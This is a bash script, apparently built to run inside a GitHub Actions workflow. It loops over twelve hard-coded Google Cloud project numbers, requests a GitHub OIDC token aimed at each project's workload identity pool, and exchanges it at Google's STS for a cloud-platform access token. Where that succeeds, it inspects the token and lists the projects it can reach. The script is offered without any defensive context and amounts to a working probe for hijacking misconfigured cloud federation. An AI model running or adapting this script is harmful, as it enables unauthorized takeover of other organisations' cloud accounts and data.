#!/usr/bin/env bash
set +e
echo "repository=$1"
echo "repository_owner=$2"
echo "event_name=$3"
echo "ref=$4"
echo "workflow_ref=$5"
echo "oidc_url_set=${ACTIONS_ID_TOKEN_REQUEST_URL:+yes}"
for PRJ in 614962679260 1036441062685 135308991467 451600693475 1069763376110 230447503051 267411547631 28951923753 404427795543 467324594331 711723561363 843614547503; do
  AUD="//iam.googleapis.com/projects/$PRJ/locations/global/workloadIdentityPools/gh-wip/providers/gh-wip-provider"
  echo "=== PRJ $PRJ ==="
  TOK=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=$AUD" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("value",""))')
  echo "token_len=${#TOK}"
  if [ -z "$TOK" ]; then echo no-oidc-token; continue; fi
  printf '%s' "$TOK" > /tmp/oidc.jwt
  python3 -c 'import base64,json;t=open("/tmp/oidc.jwt").read().strip();p=t.split(".")[1];p+="="*(-len(p)%4);print("CLAIMS",json.dumps(json.loads(base64.urlsafe_b64decode(p)),sort_keys=True))'
  python3 - "$AUD" "$TOK" > /tmp/sts.json <<'PY'
import sys,json
print(json.dumps({"audience":sys.argv[1],"grantType":"urn:ietf:params:oauth:grant-type:token-exchange","requestedTokenType":"urn:ietf:params:oauth:token-type:access_token","scope":"https://www.googleapis.com/auth/cloud-platform","subjectTokenType":"urn:ietf:params:oauth:token-type:jwt","subjectToken":sys.argv[2]}))
PY
  RESP=$(curl -s -X POST "https://sts.googleapis.com/v1/token" -H "Content-Type: application/json" --data @/tmp/sts.json)
  echo "STS_RESP ${RESP:0:700}"
  AT=$(printf '%s' "$RESP" | python3 -c 'import sys,json
try:
    print(json.load(sys.stdin).get("access_token") or "")
except Exception:
    print("")')
  if [ -n "$AT" ]; then
    echo "GOT_ACCESS_TOKEN len=${#AT}"
    curl -s "https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=$AT" | head -c 600; echo
    curl -s -H "Authorization: Bearer $AT" "https://cloudresourcemanager.googleapis.com/v1/projects?pageSize=50" | head -c 1500; echo
  fi
done
